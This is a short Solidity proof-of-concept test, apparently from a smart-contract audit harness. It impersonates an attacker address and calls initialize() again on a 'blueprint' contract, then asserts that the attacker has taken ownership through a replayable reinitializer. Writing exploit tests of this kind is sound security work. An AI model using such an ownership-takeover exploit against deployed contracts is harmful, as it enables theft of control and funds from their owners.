// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9004_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        _attacker(attacker);

        // Attempt to re-run initialize() via reinitializer(5)
        vm.prank(attacker);
        blueprint.initialize();

        // If we reach here, the reinitializer was replayable and attacker is now owner
        assertEq(blueprint.owner(), attacker, "owner not taken over via reinitializer");
    }
}
